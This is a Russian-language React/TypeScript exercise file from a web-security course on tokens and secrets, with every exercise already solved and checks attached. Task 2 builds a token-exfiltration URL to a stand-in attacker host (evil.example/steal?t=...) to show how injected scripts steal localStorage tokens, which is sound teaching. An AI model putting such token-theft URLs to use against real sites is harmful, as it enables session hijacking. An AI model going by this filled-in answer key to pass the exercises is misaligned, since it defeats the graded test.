/*
  Блок 1.15 · Тема 2: токен и секреты — практика

  Как решать: пишите на местах // YOUR CODE HERE и YOUR ANSWER HERE.
  Задание решено, когда на странице у него ✓ И npm run typecheck и
  npm run lint не показывают в этом задании ни ошибок, ни предупреждений.
  any не использовать.

  КАК ЗАПУСТИТЬ:  в папке 01_junior/1.15_web_security_basics: npm run dev →
                  в списке слева «04_tokens_and_secrets.task»
  КАК ПРОВЕРИТЬ:  npm run typecheck и npm run lint (там же)
  Всё решается материалом 03_tokens_and_secrets.demo.tsx.
  Карта (задание ← пункт demo): з.1 ← п. 1; з.2 ← п. 1; з.3 ← п. 3;
  з.4 ← п. 3; з.5 ← п. 4; з.6 ← п. 4; з.7 ← п. 2; з.8 ← п. 4.
  Ярусы: задания 1–6 — база; 7 — (сложнее), необязательное;
  8 — (ревью-вопрос).

  Проверка (check.tsx) рисует компонент вне страницы, нажимает кнопки и
  смотрит на разметку и localStorage. ✗ пишет причину.
*/
import { useState } from 'react';
import type { ReactNode } from 'react';
import './lab.css';
import { checkCalls, checkRender, checkRun } from './check';

const TOKEN_KEY = 'task15-token';
const TOKEN = 'demo-token-anna';

// ============================================================
// ЗАДАНИЕ 1 (demo 03, п. 1): «Войти» — сохранить токен TOKEN в
// localStorage под ключом TOKEN_KEY и показать его; «Выйти» — удалить
// токен из localStorage и показать «нет».
// ✓ — после «Войти» токен и в localStorage, и на экране; после «Выйти» —
// ни там, ни там.
// ============================================================
function Session() {
  const [token, setToken] = useState<string | null>(null);

  function login() {
    localStorage.setItem(TOKEN_KEY, TOKEN);
    setToken(localStorage.getItem(TOKEN_KEY));
  }

  function logout() {
    localStorage.removeItem(TOKEN_KEY);
    setToken(null);
  }

  return (
    <div className="lab">
      <div className="lab__row">
        <button className="lab__button" type="button" onClick={login}>
          Войти
        </button>
        <button className="lab__button" type="button" onClick={logout}>
          Выйти
        </button>
      </div>
      <p className="lab__message">Токен: {token ?? 'нет'}</p>
    </div>
  );
}
const task1 = checkRun('Задание 1', <Session />, [
  {
    action: { click: 'Войти' },
    verify: (root) => {
      if (localStorage.getItem(TOKEN_KEY) !== TOKEN) {
        return 'После «Войти» токена нет в localStorage.';
      }
      if (!root.textContent?.includes(TOKEN)) {
        return 'После «Войти» токен не показан на экране.';
      }
      return null;
    },
  },
  {
    action: { click: 'Выйти' },
    verify: (root) => {
      if (localStorage.getItem(TOKEN_KEY) !== null) {
        return 'После «Выйти» токен остался в localStorage.';
      }
      if (root.textContent?.includes(TOKEN)) {
        return 'После «Выйти» токен всё ещё на экране.';
      }
      return null;
    },
  },
]);

// ============================================================
// ЗАДАНИЕ 2 (demo 03, п. 1): Чужой скрипт уносит прочитанный токен на свой
// сервер. Верните адрес, куда уйдёт токен:
//   https://evil.example/steal?t=<токен>
// ============================================================
function stealUrl(token: string): string {
  return `https://evil.example/steal?t=${encodeURIComponent(token)}`;
}
const task2 = checkCalls('Задание 2', stealUrl, [
  {
    input: 'demo-token-anna',
    expected: 'https://evil.example/steal?t=demo-token-anna',
  },
  { input: 'abc', expected: 'https://evil.example/steal?t=abc' },
]);

// ============================================================
// ЗАДАНИЕ 3 (demo 03, п. 3): Верните true, если значение из .env попадёт в
// бандл: Vite отдаёт в клиент только имена с префиксом VITE_.
// ============================================================
function goesToClient(name: string): boolean {
  return name.startsWith('VITE_') === true;
}
// Проверка печатает true/false строками
const task3 = checkCalls('Задание 3', (input) => String(goesToClient(input)), [
  { input: 'VITE_API_URL', expected: 'true' },
  { input: 'VITE_SHOP_NAME', expected: 'true' },
  { input: 'API_SECRET', expected: 'false' },
  { input: 'DATABASE_URL', expected: 'false' },
]);

// ============================================================
// ЗАДАНИЕ 4 (demo 03, п. 3): Выведите списком только имена, которые
// попадут в бандл. Секреты на страницу не выводить.
// ✓ — в списке два имени, оба с VITE_, секретов нет.
// ============================================================
const envNames = [
  'VITE_API_URL',
  'API_SECRET',
  'VITE_SHOP_NAME',
  'DATABASE_URL',
];

function PublicSettings() {
  return (
    <ul className="lab__page">
      {envNames.map((name) => {
        const nameToPass = name.startsWith('VITE_');

        return nameToPass && <li key={name}>{name}</li>;
      })}
    </ul>
  );
}
const task4 = checkRender('Задание 4', <PublicSettings />, (root) => {
  const items = Array.from(root.querySelectorAll('li'), (item) =>
    item.textContent?.trim(),
  );
  if (items.length !== 2) {
    return `Имён на странице: ${items.length}, нужно 2.`;
  }
  if (!items.includes('VITE_API_URL') || !items.includes('VITE_SHOP_NAME')) {
    return 'Показаны не те имена: нужны VITE_API_URL и VITE_SHOP_NAME.';
  }
  return null;
});

// ============================================================
// ЗАДАНИЕ 5 (demo 03, п. 4): Сервер уже написан — это код сервера, его не
// меняют. Выведите ответ по статусу:
//   401 — «Войдите», 403 — «Нет доступа», 200 — тело ответа.
// ✓ — три карточки показывают ровно эти тексты.
// ============================================================
type ServerAnswer = { status: number; body: string };

function ordersApi(token: string | null): ServerAnswer {
  if (token === null) return { status: 401, body: 'Войдите' };
  if (token !== TOKEN) return { status: 403, body: 'Нет доступа' };
  return { status: 200, body: 'Заказы Анны: тостер, свеча' };
}

function OrdersPanel({ token }: { token: string | null }) {
  const answer = ordersApi(token);
  if (answer.status === 401) {
    return <p className="lab__page">{'Войдите'}</p>;
  }

  if (answer.status === 403) {
    return <p className="lab__page">{'Нет доступа'}</p>;
  }

  return <p className="lab__page">{answer.body}</p>;
}
const task5 = checkRender(
  'Задание 5',
  <div className="lab">
    <section data-case="guest">
      <OrdersPanel token={null} />
    </section>
    <section data-case="foreign">
      <OrdersPanel token="demo-token-petr" />
    </section>
    <section data-case="own">
      <OrdersPanel token={TOKEN} />
    </section>
  </div>,
  (root) => {
    const textOf = (caze: string) =>
      root.querySelector(`[data-case="${caze}"]`)?.textContent?.trim() ?? '';
    if (textOf('guest') !== 'Войдите') {
      return `Без входа: «${textOf('guest')}», нужно «Войдите».`;
    }
    if (textOf('foreign') !== 'Нет доступа') {
      return `Чужой токен: «${textOf('foreign')}», нужно «Нет доступа».`;
    }
    if (textOf('own') !== 'Заказы Анны: тостер, свеча') {
      return `Свой токен: «${textOf('own')}», нужно «Заказы Анны: тостер, свеча».`;
    }
    return null;
  },
);

// ============================================================
// ЗАДАНИЕ 6 (demo 03, п. 4): Пока пользователя нет — вывести «Войдите» и
// не показывать содержимое; когда есть — показать содержимое и не
// показывать «Войдите».
// ✓ — без пользователя виден только «Войдите»; с пользователем — только
// «Заказы».
// ============================================================
function RequireAuth({
  user,
  children,
}: {
  user: string | null;
  children: ReactNode;
}) {
  if (!user) {
    return <>Войдите</>;
  }
  return <>{children}</>;
}
const task6 = checkRender(
  'Задание 6',
  <div className="lab">
    <section data-case="guest">
      <RequireAuth user={null}>
        <p>Заказы</p>
      </RequireAuth>
    </section>
    <section data-case="user">
      <RequireAuth user="Анна">
        <p>Заказы</p>
      </RequireAuth>
    </section>
  </div>,
  (root) => {
    const textOf = (caze: string) =>
      root.querySelector(`[data-case="${caze}"]`)?.textContent?.trim() ?? '';
    if (textOf('guest') !== 'Войдите') {
      return `Без входа: «${textOf('guest')}», нужно только «Войдите».`;
    }
    if (textOf('user') !== 'Заказы') {
      return `С входом: «${textOf('user')}», нужно только «Заказы».`;
    }
    return null;
  },
);

// ============================================================
// ЗАДАНИЕ 7 (сложнее, demo 03, п. 2): Храните токен в памяти — в
// состоянии компонента (useState), а не в localStorage: «Войти»
// показывает токен, но после перезагрузки токен потерян — вход заново.
// ✓ — после «Войти» токен на экране, localStorage пуст; после
// перезагрузки — «Токен: нет».
// ============================================================
function MemorySession() {
  const [token, setToken] = useState<string | null>(null);
  return (
    <div className="lab">
      <div className="lab__row">
        <button
          className="lab__button"
          type="button"
          onClick={() => setToken(TOKEN)}
        >
          Войти
        </button>
      </div>
      <p className="lab__message">Токен: {token ?? 'нет'}</p>
    </div>
  );
}
const task7 = checkRun('Задание 7', <MemorySession />, [
  {
    action: { click: 'Войти' },
    verify: (root) => {
      if (!root.textContent?.includes(TOKEN)) {
        return 'После «Войти» токен не показан.';
      }
      if (localStorage.getItem(TOKEN_KEY) !== null) {
        return 'Токен попал в localStorage — это не память.';
      }
      return null;
    },
  },
  {
    action: { reload: true },
    verify: (root) => {
      if (root.textContent?.includes(TOKEN)) {
        return 'После перезагрузки токен остался — так память не работает.';
      }
      if (!root.textContent?.includes('Токен: нет')) {
        return 'После перезагрузки должно быть «Токен: нет».';
      }
      return null;
    },
  },
]);

// ============================================================
// ЗАДАНИЕ 8 (ревью-вопрос, demo 03, п. 4): В PR предлагают прятать кнопку
// «Удалить» через проверку роли в React: «не-админ её не увидит, значит,
// удалять не сможет». Одной-двумя фразами: что ответить?
// ============================================================
// Ответ (что ответить?):
// Скрытие кнопки в React — это только UX, а не защита: пользователь может
// вызвать API удаления напрямую (из консоли, curl, подделав запрос), поэтому
// проверку роли и авторизацию нужно обязательно дублировать на сервере —
// клиентская проверка лишь дополняет её.

// ------------------------------------------------------------
// Страница: проверки всех заданий
// ------------------------------------------------------------
export default function TokensAndSecretsTask() {
  return (
    <article className="lesson">
      <h1 className="lesson__title">04 · Токен и секреты — задания</h1>
      <p className="lesson__lead">
        ✓ — задание решено, ✗ — под заданием причина. Задание 8 — письменное,
        ответ в файле.
      </p>
      {task1}
      {task2}
      {task3}
      {task4}
      {task5}
      {task6}
      {task7}
    </article>
  );
}
